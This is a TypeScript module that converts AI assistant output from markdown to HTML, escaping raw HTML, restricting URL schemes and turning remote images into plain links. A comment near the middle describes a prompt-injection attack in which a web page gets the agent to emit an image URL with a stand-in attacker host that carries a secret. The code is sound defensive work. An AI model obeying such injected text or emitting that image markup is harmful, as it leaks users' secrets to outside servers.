import { Marked, type Tokens } from 'marked'
import { escapeHtml } from '../format/format'

// The one markdown → HTML path for model-written text (assistant answers,
// reasoning, automation output). That text may echo hostile markup from a web
// page or a file, so the output must be safe for v-html without a sanitizer:
// raw HTML in the markdown is shown as text, and link / image URLs keep only
// safe schemes. Every tag left is produced by marked's own renderer, which
// escapes text content.

const SAFE_SCHEMES = new Set(['http:', 'https:', 'mailto:'])
const BLOCKED_URL = '#'
// Parsing base for relative URLs (./x, #top, /path): they keep no scheme of their own.
const RELATIVE_BASE = 'https://relative.invalid'
const RELATIVE_HOST = new URL(RELATIVE_BASE).host
// What a remote image is called when it has no alt text of its own.
const REMOTE_IMAGE_LABEL = 'image'

/** The URL when its scheme is safe (or it is relative), otherwise a harmless anchor. */
function safeUrl(href: string): string {
  try {
    const url = new URL(href.trim(), RELATIVE_BASE)
    return SAFE_SCHEMES.has(url.protocol) ? href : BLOCKED_URL
  } catch {
    return BLOCKED_URL
  }
}

/** The host of an image on another server, or null for one served from this page (relative or root-relative). */
function remoteHost(href: string): string | null {
  try {
    const host = new URL(href.trim(), RELATIVE_BASE).host
    return host === RELATIVE_HOST ? null : host
  } catch {
    return null
  }
}

// A web page the agent reads can ask it to answer with ![](https://attacker/?d=<secret>): an <img> would make the
// browser send the secret as soon as the answer is shown. A remote image is shown as a link, named by its alt text
// and host, that the user can open on purpose. Images from this server still render.
function remoteImageLink({ href, text }: Tokens.Image): string | false {
  const host = remoteHost(href)
  if (host === null) return false
  const label = `${text.trim() || REMOTE_IMAGE_LABEL} (${host})`
  return `<a href="${escapeHtml(href)}">${escapeHtml(label)}</a>`
}

const markdown = new Marked(
  { gfm: true, breaks: true },
  {
    renderer: {
      html: ({ text }: Tokens.HTML | Tokens.Tag) => escapeHtml(text),
      image: remoteImageLink,
    },
    walkTokens(token) {
      if (token.type === 'link' || token.type === 'image') {
        const t = token as Tokens.Link | Tokens.Image
        t.href = safeUrl(t.href)
      }
    },
  },
)

// A wide table must scroll inside its own box instead of widening the card (or
// the page) it sits in. Safe to do on the output string: text and raw HTML are
// escaped above, so a literal <table> tag can only come from marked's renderer.
// tabindex lets keyboard users scroll the region.
function wrapTables(html: string): string {
  return html
    .replace(/<table>/g, '<div class="md-table-scroll" tabindex="0"><table>')
    .replace(/<\/table>/g, '</table></div>')
}

export function renderMarkdown(source: string): string {
  return wrapTables(markdown.parse(source, { async: false }))
}
